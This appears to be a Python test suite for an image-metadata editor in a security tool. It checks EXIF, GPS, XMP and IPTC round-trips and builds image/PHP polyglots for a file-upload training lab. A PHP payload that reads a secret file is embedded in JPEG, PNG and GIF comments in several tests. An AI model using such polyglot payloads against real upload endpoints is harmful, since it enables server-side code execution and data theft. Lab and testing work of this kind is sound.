"""The native Metachanger workbench — the `exif_*` engine (format detection, and a
read/write round-trip for all 52 editable fields across Comment, EXIF/GPS, XMP
and IPTC, in JPEG / PNG / GIF) and the MetachangerDialog popup it drives. The
engine is pure, so most of this needs no display; it also needs no exiftool
binary and no Pillow (the 'still a valid image' and cross-read checks use Pillow
when it happens to be installed).

The headline case is the polyglot: a real image whose Comment metadata carries a
PHP payload, saved under any extension — the Web Security Academy file-upload
lab. We assert the payload bytes survive AND the container stays parseable."""
import io
import unittest

from _bootstrap import mitmagick as R
from _tk import tk, root as _tk_root, settle

_root = _tk_root()

try:
    from PIL import Image
except Exception:                       # Pillow is optional
    Image = None

PAYLOAD = "<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>"


def _img(fmt):
    """A tiny real image of `fmt` via Pillow, or None when Pillow is absent."""
    if Image is None:
        return None
    b = io.BytesIO()
    Image.new('RGB', (37, 21), (90, 140, 200)).save(b, format=fmt)
    return b.getvalue()


def _valid(fmt_bytes):
    """True when Pillow can decode the bytes (skipped as True without Pillow)."""
    if Image is None:
        return True
    im = Image.open(io.BytesIO(fmt_bytes))
    im.load()
    return True


class EngineFormat(unittest.TestCase):
    def test_detect_by_magic(self):
        self.assertEqual(R.exif_format(b'\xff\xd8\xff\xe0')[0], 'JPEG')
        self.assertEqual(R.exif_format(b'\x89PNG\r\n\x1a\n')[0], 'PNG')
        self.assertEqual(R.exif_format(b'GIF89a....')[0], 'GIF')
        self.assertEqual(R.exif_format(b'nope')[0], 'Unknown')

    def test_scan_reports_magic_and_size(self):
        info = R.exif_scan(b'\xff\xd8\xff\xe0abcd')
        self.assertEqual(info['format'], 'JPEG')
        self.assertEqual(info['size'], 8)
        self.assertTrue(info['magic'].startswith('ff d8 ff e0'))
        self.assertIn('Hex', info['report'])


@unittest.skipIf(Image is None, 'Pillow not installed')
class JpegRoundTrip(unittest.TestCase):
    def test_comment_payload_is_a_valid_polyglot(self):
        out, notes = R.exif_apply(_img('JPEG'), {'Comment': PAYLOAD})
        self.assertIn(PAYLOAD.encode(), out)         # payload embedded
        self.assertTrue(_valid(out))                 # still a real JPEG
        self.assertEqual(R.exif_scan(out)['fields']['Comment'], PAYLOAD)

    def test_exif_ascii_fields_round_trip(self):
        out, _ = R.exif_apply(_img('JPEG'),
                              {'Artist': 'carlos', 'Software': 'mitmagick',
                               'Copyright': 'ACME'})
        self.assertTrue(_valid(out))
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['Artist'], 'carlos')
        self.assertEqual(f['Software'], 'mitmagick')
        self.assertEqual(f['Copyright'], 'ACME')

    def test_usercomment_round_trips_via_exif_subifd(self):
        out, _ = R.exif_apply(_img('JPEG'), {'UserComment': 'secret note'})
        self.assertTrue(_valid(out))
        self.assertEqual(R.exif_scan(out)['fields']['UserComment'], 'secret note')

    def test_editing_comment_twice_does_not_stack(self):
        out, _ = R.exif_apply(_img('JPEG'), {'Comment': 'first'})
        out, _ = R.exif_apply(out, {'Comment': 'second'})
        self.assertEqual(R.exif_scan(out)['fields']['Comment'], 'second')
        self.assertEqual(len(R._exif_jpeg_comments(out)), 1)


@unittest.skipIf(Image is None, 'Pillow not installed')
class PngRoundTrip(unittest.TestCase):
    def test_text_fields_round_trip_and_stay_valid(self):
        out, _ = R.exif_apply(_img('PNG'),
                              {'Comment': PAYLOAD, 'Copyright': 'ACME'})
        self.assertIn(PAYLOAD.encode(), out)
        self.assertTrue(_valid(out))
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['Comment'], PAYLOAD)
        self.assertEqual(f['Copyright'], 'ACME')

    def test_empty_value_removes_the_chunk(self):
        out, _ = R.exif_apply(_img('PNG'), {'Comment': 'x'})
        self.assertEqual(R.exif_scan(out)['fields']['Comment'], 'x')
        out, _ = R.exif_apply(out, {'Comment': ''})
        self.assertEqual(R.exif_scan(out)['fields']['Comment'], '')


@unittest.skipIf(Image is None, 'Pillow not installed')
class GifRoundTrip(unittest.TestCase):
    def test_comment_round_trips_and_stays_valid(self):
        out, notes = R.exif_apply(_img('GIF'), {'Comment': PAYLOAD})
        self.assertIn(PAYLOAD.encode(), out)
        self.assertTrue(_valid(out))
        self.assertEqual(R.exif_scan(out)['fields']['Comment'], PAYLOAD)

    def test_only_comment_is_writable(self):
        self.assertEqual(R.exif_scan(_img('GIF'))['writable'], {'Comment'})


class UnsupportedFormat(unittest.TestCase):
    def test_unknown_is_saved_unchanged_with_a_note(self):
        out, notes = R.exif_apply(b'this is not an image', {'Comment': 'x'})
        self.assertEqual(out, b'this is not an image')
        self.assertTrue(notes and 'no supported' in notes[0].lower())


class HexView(unittest.TestCase):
    DATA = bytes(range(256)) * 4            # 1024 bytes

    def test_hexdump_limit_vs_all(self):
        self.assertIn('more bytes', R.exif_hexdump(self.DATA, 64))
        self.assertNotIn('more bytes', R.exif_hexdump(self.DATA, None))
        self.assertEqual(len(R.exif_hexdump(self.DATA, None).split('\n')),
                         (len(self.DATA) + 15) // 16)

    def test_scan_hex_limit_threads_into_the_report(self):
        self.assertIn('first 512 of 1024 bytes',
                      R.exif_scan(self.DATA, 512)['report'])
        self.assertIn('all 1024 bytes', R.exif_scan(self.DATA, None)['report'])


@unittest.skipIf(Image is None, 'Pillow not installed')
class NoMetadataHint(unittest.TestCase):
    def test_stripped_image_explains_why_fields_are_empty(self):
        # A plain (metadata-stripped) image — like one downloaded from the web.
        b = io.BytesIO(); Image.new('RGB', (32, 32), (9, 9, 9)).save(b, 'JPEG')
        rep = R.exif_scan(b.getvalue())['report']
        self.assertIn('none found', rep)
        self.assertIn('Save file to add them', rep)

    def test_image_with_metadata_has_no_hint(self):
        b = io.BytesIO(); Image.new('RGB', (32, 32), (9, 9, 9)).save(b, 'JPEG')
        withmeta, _ = R.exif_apply(b.getvalue(), {'Artist': 'carlos'})
        self.assertNotIn('none found', R.exif_scan(withmeta)['report'])

    def test_unknown_format_says_no_writable_metadata(self):
        self.assertIn('no writable text metadata',
                      R.exif_scan(b'not an image at all')['report'])


@unittest.skipIf(Image is None, 'Pillow not installed')
class RealWorldExif(unittest.TestCase):
    def test_reads_pillow_written_exif(self):
        # Pillow writes a real (big-endian) TIFF — not our own writer's output —
        # so this guards the reader against actual camera/editor metadata.
        im = Image.new('RGB', (64, 48), (10, 20, 30))
        exif = Image.Exif()
        exif[0x010E] = 'desc'; exif[0x013B] = 'carlos'; exif[0x0131] = 'editor'
        b = io.BytesIO(); im.save(b, 'JPEG', exif=exif)
        f = R.exif_scan(b.getvalue())['fields']
        self.assertEqual(f['ImageDescription'], 'desc')
        self.assertEqual(f['Artist'], 'carlos')
        self.assertEqual(f['Software'], 'editor')


class FieldRegistry(unittest.TestCase):
    def test_fifty_two_fields_across_comment_exif_gps_xmp_iptc(self):
        from collections import Counter
        self.assertEqual(len(R.EXIF_FIELDS), 52)
        self.assertEqual(len(set(R.EXIF_FIELDS)), 52)      # all names unique
        c = Counter(f.group for f in R._FIELDS)
        self.assertEqual(dict(c), {'Comment': 1, 'EXIF · Image': 15,
                                   'EXIF · Camera': 16, 'GPS': 3,
                                   'XMP': 7, 'IPTC': 10})
        # Comment is the only multi-line box; UserComment is now an EXIF textline.
        self.assertEqual(R._MULTILINE_FIELDS, ['Comment'])
        uc = next(f for f in R._FIELDS if f.name == 'UserComment')
        self.assertEqual((uc.group, uc.multiline), ('EXIF · Camera', False))


@unittest.skipIf(Image is None, 'Pillow not installed')
class ExifNumericAndGps(unittest.TestCase):
    """Numeric IFD0 / Exif-sub-IFD tags and GPS, cross-checked against Pillow so
    the bytes are real EXIF a camera/editor would read, not just our own echo."""

    def _written(self, edits):
        out, _ = R.exif_apply(_img('JPEG'), edits)
        self.assertTrue(_valid(out))
        return out

    def test_numeric_tags_round_trip(self):
        out = self._written({'Orientation': '6', 'ResolutionUnit': '2',
                             'ISO': '800', 'Rating': '4'})
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['Orientation'], '6')
        self.assertEqual(f['ISO'], '800')
        self.assertEqual(f['Rating'], '4')

    def test_rational_tags_round_trip(self):
        out = self._written({'FNumber': '2.8', 'ExposureTime': '0.005',
                             'FocalLength': '50', 'XResolution': '300'})
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['FNumber'], '2.8')
        self.assertEqual(f['FocalLength'], '50')
        self.assertAlmostEqual(float(f['ExposureTime']), 0.005, places=4)

    def test_exif_subifd_text_round_trips(self):
        out = self._written({'DateTimeOriginal': '2023:05:06 07:08:09',
                             'LensModel': '50mm', 'CameraOwnerName': 'carlos'})
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['DateTimeOriginal'], '2023:05:06 07:08:09')
        self.assertEqual(f['LensModel'], '50mm')
        self.assertEqual(f['CameraOwnerName'], 'carlos')

    def test_gps_round_trips_within_tolerance(self):
        out = self._written({'GPSLatitude': '51.5074',
                             'GPSLongitude': '-0.1278', 'GPSAltitude': '35.0'})
        f = R.exif_scan(out)['fields']
        self.assertAlmostEqual(float(f['GPSLatitude']), 51.5074, places=3)
        self.assertAlmostEqual(float(f['GPSLongitude']), -0.1278, places=3)
        self.assertAlmostEqual(float(f['GPSAltitude']), 35.0, places=1)

    def test_pillow_reads_our_exif_and_gps(self):
        out = self._written({'Artist': 'carlos', 'Orientation': '6',
                             'ISO': '400', 'FNumber': '1.8',
                             'GPSLatitude': '40.7128', 'GPSLongitude': '-74.0060'})
        from PIL.ExifTags import Base
        im = Image.open(io.BytesIO(out))
        ex = im.getexif()
        self.assertEqual(ex.get(Base.Artist.value), 'carlos')
        self.assertEqual(ex.get(Base.Orientation.value), 6)
        sub = ex.get_ifd(0x8769)
        self.assertEqual(sub.get(0x8827), 400)
        self.assertAlmostEqual(float(sub.get(0x829D)), 1.8, places=3)
        gps = ex.get_ifd(0x8825)
        self.assertEqual(gps.get(1), 'N')             # latitude ref
        self.assertEqual(gps.get(3), 'W')             # longitude ref

    def test_untouched_numeric_tag_survives_a_later_comment_edit(self):
        out = self._written({'ISO': '800', 'Artist': 'carlos'})
        out2, _ = R.exif_apply(out, {'Comment': 'later'})
        f = R.exif_scan(out2)['fields']
        self.assertEqual(f['ISO'], '800')             # not dropped by the merge
        self.assertEqual(f['Artist'], 'carlos')
        self.assertEqual(f['Comment'], 'later')


@unittest.skipIf(Image is None, 'Pillow not installed')
class XmpRoundTrip(unittest.TestCase):
    def test_xmp_fields_round_trip_and_stay_valid(self):
        out, _ = R.exif_apply(_img('JPEG'),
                              {'Title': 'My Title', 'Creator': 'Alice; Bob',
                               'Subject': 'red; green; blue', 'Rights': 'CC0',
                               'CreatorTool': 'MitMagick', 'Label': 'Review'})
        self.assertTrue(_valid(out))
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['Title'], 'My Title')
        self.assertEqual(f['Rights'], 'CC0')
        self.assertEqual(f['CreatorTool'], 'MitMagick')
        self.assertEqual(f['Label'], 'Review')
        self.assertEqual(f['Creator'], 'Alice; Bob')          # seq, joined
        self.assertEqual(set(f['Subject'].split('; ')), {'red', 'green', 'blue'})

    def test_xmp_escapes_special_characters(self):
        out, _ = R.exif_apply(_img('JPEG'), {'Title': 'a <b> & "c"'})
        self.assertTrue(_valid(out))
        self.assertEqual(R.exif_scan(out)['fields']['Title'], 'a <b> & "c"')

    def test_xmp_section_appears_in_report(self):
        out, _ = R.exif_apply(_img('JPEG'), {'Title': 'T'})
        self.assertIn('── XMP ──', R.exif_scan(out)['report'])


@unittest.skipIf(Image is None, 'Pillow not installed')
class IptcRoundTrip(unittest.TestCase):
    def test_iptc_fields_round_trip(self):
        out, _ = R.exif_apply(_img('JPEG'),
                              {'By-line': 'Jane Doe', 'Caption': 'a caption',
                               'Keywords': 'red; green; blue',
                               'CopyrightNotice': '(c) 2024', 'City': 'London'})
        self.assertTrue(_valid(out))
        f = R.exif_scan(out)['fields']
        self.assertEqual(f['By-line'], 'Jane Doe')
        self.assertEqual(f['Caption'], 'a caption')
        self.assertEqual(f['CopyrightNotice'], '(c) 2024')
        self.assertEqual(set(f['Keywords'].split('; ')), {'red', 'green', 'blue'})

    def test_pillow_reads_our_iptc(self):
        from PIL import IptcImagePlugin
        out, _ = R.exif_apply(_img('JPEG'),
                              {'By-line': 'Jane Doe', 'Keywords': 'a; b'})
        im = Image.open(io.BytesIO(out))
        ipt = IptcImagePlugin.getiptcinfo(im) or {}
        self.assertEqual(ipt.get((2, 80)), b'Jane Doe')
        self.assertEqual(ipt.get((2, 25)), [b'a', b'b'])


@unittest.skipIf(Image is None, 'Pillow not installed')
class AllWritableFields(unittest.TestCase):
    """Write a value to every writable field at once, read them all back."""

    @staticmethod
    def _sample(f):
        enc = f.spec[2] if f.container == 'exif' else None
        if enc in ('short', 'long'):
            return '3'
        if enc in ('rational', 'srational'):
            return '1.5'
        if enc == 'gpslat':
            return '12.34'
        if enc == 'gpslon':
            return '-56.78'
        if enc == 'gpsalt':
            return '9.0'
        return 'v_' + f.name.replace('-', '')

    def test_every_field_survives_a_full_write(self):
        edits = {f.name: self._sample(f) for f in R._FIELDS}
        out, _ = R.exif_apply(_img('JPEG'), edits)
        self.assertTrue(_valid(out))
        f = R.exif_scan(out)['fields']
        missing = [name for name in R.EXIF_FIELDS if not f.get(name)]
        self.assertEqual(missing, [], 'these fields did not round-trip: %s' % missing)


@unittest.skipIf(_root is None, 'no display for Tk')
class MetachangerMenu(unittest.TestCase):
    def tearDown(self):
        settle()

    def test_metachanger_is_in_every_tools_section(self):
        self.assertIn('Metachanger', [l for l, _ in R.send_tools_rows()])
        self.assertIn('Metachanger', [l for l, _ in R.tools_rows([], _root)])


@unittest.skipIf(_root is None or Image is None, 'no display / no Pillow')
class MetachangerDialogUI(unittest.TestCase):
    def tearDown(self):
        settle()

    def test_opens_and_populates_fields_from_the_image(self):
        src, _ = R.exif_apply(_img('JPEG'), {'Comment': 'hi', 'Artist': 'carlos'})
        d = R.MetachangerDialog(_root, data=src, filename='avatar.jpg')
        try:
            self.assertEqual(d._field_value('Comment'), 'hi')
            self.assertEqual(d._field_value('Artist'), 'carlos')
        finally:
            d.destroy()

    def test_editing_a_field_then_applying_embeds_the_payload(self):
        d = R.MetachangerDialog(_root, data=_img('JPEG'), filename='a.jpg')
        try:
            d._set_field('Comment', PAYLOAD)
            info = R.exif_scan(d._data)
            edits = {n: d._field_value(n)
                     for n in R.EXIF_FIELDS if n in info['writable']}
            out, _ = R.exif_apply(d._data, edits)
            self.assertIn(PAYLOAD.encode(), out)
            self.assertTrue(_valid(out))
        finally:
            d.destroy()

    def test_layout_has_no_status_or_format_labels(self):
        # The format/size and status labels were removed; that info lives in the
        # File info pane now. Comment is the one multi-line box (under the tabs);
        # User Comment is a single-line field on the EXIF · Camera tab.
        d = R.MetachangerDialog(_root, data=_img('JPEG'), filename='a.jpg')
        try:
            self.assertFalse(hasattr(d, '_status'))
            self.assertFalse(hasattr(d, '_fmt_lbl'))
            self.assertEqual(d._fields['Comment'][0], 'text')
            self.assertEqual(d._fields['UserComment'][0], 'entry')
        finally:
            d.destroy()

    def test_gif_disables_non_comment_fields(self):
        d = R.MetachangerDialog(_root, data=_img('GIF'), filename='a.gif')
        try:
            _kind, artist_w, _var = d._fields['Artist']
            self.assertEqual(str(artist_w.cget('state')), 'disabled')
            _kind, comment_w, _ = d._fields['Comment']
            self.assertEqual(str(comment_w.cget('state')), 'normal')
        finally:
            d.destroy()

    def _hex_rows(self, d):
        import re
        return len(re.findall(r'(?m)^[0-9a-f]{8}  ',
                              d.info_txt.get('1.0', 'end')))

    def test_view_section_sees_more_all_and_resets(self):
        data = bytes(range(256)) * 20          # 5120 bytes → 320 rows in full
        d = R.MetachangerDialog(_root, data=data)
        try:
            labels = [l for l, _ in d._opt_extra()]
            for row in ('See more', 'See all', 'Reset'):
                self.assertIn(row, labels)
            base = self._hex_rows(d)
            self.assertEqual(base, 32)         # 512 bytes shown by default
            d._hex_more()
            self.assertEqual(self._hex_rows(d), base + 50)
            d._hex_all()
            self.assertEqual(self._hex_rows(d), len(data) // 16)
            d._hex_reset()
            self.assertEqual(self._hex_rows(d), base)
        finally:
            d.destroy()

    def test_fields_are_grouped_into_five_tabs(self):
        d = R.MetachangerDialog(_root, data=_img('JPEG'), filename='a.jpg')
        try:
            self.assertTrue(hasattr(d, '_tabs'))
            tabs = [d._tabs.tab(t, 'text').strip() for t in d._tabs.tabs()]
            self.assertEqual(tabs, ['EXIF · Image', 'EXIF · Camera',
                                    'GPS', 'XMP', 'IPTC'])
            # every non-multiline registry field has an editable entry widget;
            # Comment is the lone multi-line box.
            for f in R._FIELDS:
                self.assertIn(f.name, d._fields)
                self.assertEqual(d._fields[f.name][0],
                                 'text' if f.multiline else 'entry')
            self.assertEqual(d._fields['UserComment'][0], 'entry')
        finally:
            d.destroy()

    def test_a_field_from_each_group_round_trips_through_the_dialog(self):
        d = R.MetachangerDialog(_root, data=_img('JPEG'), filename='a.jpg')
        try:
            for name, val in (('ISO', '200'), ('GPSLatitude', '12.5'),
                              ('Title', 'hello'), ('By-line', 'carlos')):
                d._set_field(name, val)
            info = R.exif_scan(d._data)
            edits = {n: d._field_value(n)
                     for n in R.EXIF_FIELDS if n in info['writable']}
            out, _ = R.exif_apply(d._data, edits)
            self.assertTrue(_valid(out))
            f = R.exif_scan(out)['fields']
            self.assertEqual(f['ISO'], '200')
            self.assertAlmostEqual(float(f['GPSLatitude']), 12.5, places=3)
            self.assertEqual(f['Title'], 'hello')
            self.assertEqual(f['By-line'], 'carlos')
        finally:
            d.destroy()

    def test_open_fills_fields_from_the_selected_file(self):
        import os
        import tempfile
        im = Image.new('RGB', (50, 40), (1, 2, 3))
        exif = Image.Exif(); exif[0x013B] = 'carlos'
        raw = io.BytesIO(); im.save(raw, 'JPEG', exif=exif)
        withcom, _ = R.exif_apply(raw.getvalue(), {'Comment': 'hi from file'})
        p = os.path.join(tempfile.mkdtemp(), 'avatar.jpg')
        with open(p, 'wb') as fh:
            fh.write(withcom)
        d = R.MetachangerDialog(_root)
        orig = R.filedialog.askopenfilename
        R.filedialog.askopenfilename = lambda *a, **k: p
        try:
            self.assertEqual(d._field_value('Artist'), '')   # empty before open
            d._open()
            self.assertEqual(d._field_value('Comment'), 'hi from file')
            self.assertEqual(d._field_value('Artist'), 'carlos')
        finally:
            R.filedialog.askopenfilename = orig
            d.destroy()


if __name__ == '__main__':
    unittest.main()
